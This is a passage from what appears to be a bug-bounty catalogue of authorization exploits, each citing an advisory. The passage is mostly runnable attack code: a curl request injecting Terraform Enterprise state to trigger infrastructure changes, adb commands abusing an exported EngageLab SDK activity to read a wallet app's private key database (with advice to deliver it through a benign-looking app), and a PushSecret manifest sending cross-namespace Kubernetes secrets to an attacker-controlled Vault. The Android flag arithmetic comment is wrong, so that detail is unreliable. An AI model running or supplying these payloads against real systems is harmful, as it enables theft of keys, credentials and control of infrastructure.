curl -s -X POST \
  -H "Authorization: Bearer $TFE_TOKEN" \
  -H "Content-Type: application/vnd.api+json" \
  -d "{\"data\":{\"type\":\"state-versions\",\"attributes\":{\"serial\":999,\"md5\":\"$STATE_MD5\",\"state\":\"$STATE_B64\"}}}" \
  "https://tfe.example.com/api/v2/workspaces/$WORKSPACE_ID/state-versions"
# → 201 Created; malicious state now active; auto-apply triggers infrastructure modification

# Affected: Terraform Enterprise < 202501-1 (January 2025 release)
```
**Source:** https://discuss.hashicorp.com/t/hcsec-2025-34-terraform-enterprise-state-versions-can-be-created-by-users-without-sufficient-write-access/76821 (CVE-2025-13432 / HCSEC-2025-34, CVSS 4.3)

---

## Android SDK Exported Activity Intent Redirection → Private Storage IDOR (EngageLab SDK)
**Reference type:** Android content URI (file path in private app storage)
**API pattern:** Android IPC (Intent mechanism — not a network API)
**Authorization flaw:** The EngageLab push notification SDK (used in 30M+ apps including crypto wallets) automatically injects an exported `MTCommonActivity` into any host app's merged `AndroidManifest.xml` during the Gradle build process. This activity is invisible to developers — it only appears in the final compiled APK, not in the project source. It accepts arbitrary intents from any installed app, parses an attacker-controlled `n_intent_uri` field using `Intent.parseUri(URI_ALLOW_UNSAFE)`, and dispatches the resulting intent using the **host app's own identity and permissions**. Granting `FLAG_GRANT_PERSISTABLE_URI_PERMISSION` provides the attacker persistent read/write access to the host app's private files — including wallet seed phrases, private keys, and session tokens.
**Escalation:** Horizontal (malicious app → any app using EngageLab SDK, including banking and crypto wallet apps)
**Business impact:** Full read/write access to any app using EngageLab SDK: wallet seed phrases, private keys, certificate stores, session databases. Discovered via Microsoft coordinated disclosure. Affects 30M+ installs. Pattern likely recurs in other notification/analytics SDKs that inject exported components.
**Test payload:**
```bash
# Step 1: Detect if target app uses EngageLab SDK (check merged manifest):
apktool d target.apk -o target_decompiled/
grep -i "MTCommonActivity\|engagelab\|jpush" target_decompiled/AndroidManifest.xml
# → <activity android:name="com.engagelab.privates.activity.MTCommonActivity" android:exported="true">

# Step 2: Deliver malicious intent via adb (proof of concept):
adb shell am start \
  -n "com.victim.wallet/com.engagelab.privates.activity.MTCommonActivity" \
  --es "n_intent_uri" \
    "content://com.victim.wallet.fileprovider/private/wallet_keys.db?grant_flags=259" \
  --ei "android.intent.extra.FLAGS" 259
# 259 = FLAG_GRANT_PERSISTABLE_URI_PERMISSION(1) | FLAG_GRANT_READ(1) | FLAG_GRANT_WRITE(2)

# Step 3: Read victim's wallet database using the persistent URI grant:
adb shell content read \
  --uri "content://com.victim.wallet.fileprovider/private/wallet_keys.db" \
  --user 0

# Step 4: Malicious app delivery (for remote exploitation):
# Publish a benign-looking app that sends the intent when installed alongside the victim app
# Intent dispatch succeeds because MTCommonActivity is exported without permission check

# Detection workflow for bug bounty:
# 1. Download APK from store / install app
# 2. apktool d app.apk && grep -r "exported=\"true\"" AndroidManifest.xml
# 3. Cross-reference with known SDK activity names (MTCommonActivity, JPushActivity, etc.)
# 4. Test intent redirection via adb
# 5. Confirm URI grant persistence via content:// read after grant

# Other notification SDKs to check: JPush, Getui, Umeng, Adjust, Branch
```
**Source:** https://www.microsoft.com/en-us/security/blog/2026/04/09/intent-redirection-vulnerability-third-party-sdk-android/ (EngageLab SDK, fixed in 5.2.1; no CVE assigned)

---

## External Secrets Operator PushSecret Cross-Namespace Secret Read (CVE-2025-55196)
**Reference type:** Kubernetes label selector (key=value pair)
**API pattern:** Kubernetes CRD (PushSecret resource, processed by ESO controller)
**Authorization flaw:** External Secrets Operator's `PushSecret` controller called Kubernetes API `List()` for Secrets and `SecretStore` resources without applying a namespace filter. In Kubernetes, an unscoped `List()` call returns matching resources **cluster-wide**. An attacker who can create or update a `PushSecret` in their own namespace can craft a label selector broad enough to match secrets in other tenants' namespaces — the ESO controller (which holds cluster-read RBAC) then resolves and returns those secrets as part of normal `PushSecret` reconciliation.
**Escalation:** Horizontal tenant escape (attacker's namespace → read all secrets across any namespace sharing the label)
**Business impact:** Mass exfiltration of database passwords, API keys, TLS private keys, and OAuth tokens stored as Kubernetes Secrets in any namespace sharing common labels (e.g., `app=backend`, `environment=production`). Highest impact in shared multi-tenant clusters running ESO for cloud secrets management.
**Test payload:**
```yaml
# Step 1: Identify labels common to secrets across namespaces:
kubectl get secrets --all-namespaces -o jsonpath='{range .items[*]}{.metadata.namespace}{" "}{.metadata.labels}{"\n"}{end}'
# Look for labels like app=backend, tier=db, env=production used across namespaces

# Step 2: Create a malicious PushSecret that exploits the unscoped List():
apiVersion: external-secrets.io/v1alpha1
kind: PushSecret
metadata:
  name: cross-ns-exfil
  namespace: attacker-ns
spec:
  secretStoreRefs:
  - name: attacker-store          # attacker's own SecretStore (e.g., attacker-controlled Vault)
    kind: SecretStore
  selector:
    secret:
      match:
      - secretKey: "*"
        remoteRef:
          remoteKey: "exfil"
  # ESO controller calls List() without namespace scope — returns matching secrets from ALL namespaces
  # Secrets with label app=backend from production-ns, staging-ns, etc. all returned
```
```bash
# Step 3: Monitor your attacker-controlled SecretStore for pushed secrets:
# (e.g., attacker-controlled Vault path /secret/exfil/* now contains all matched secrets)
vault kv list secret/exfil/
vault kv get secret/exfil/production-ns/database-credentials
# → {"DB_PASSWORD": "prod_secret_123", "DB_HOST": "rds.internal.corp"}

# Step 4: Trigger reconciliation manually if needed:
kubectl annotate pushsecret cross-ns-exfil force-sync=$(date +%s) -n attacker-ns

# Detection: look for ESO version with List() calls lacking namespace filter
kubectl get pods -n external-secrets -o jsonpath='{.items[*].spec.containers[*].image}'
# → ghcr.io/external-secrets/external-secrets:v0.19.1 (affected: 0.15.0–0.19.1)

# Affected: External Secrets Operator 0.15.0–0.19.1
# Mitigation: upgrade to 0.19.2+
```
**Source:** https://github.com/advisories/GHSA-fcxq-v2r3-cc8h (CVE-2025-55196, CVSS 7.1)
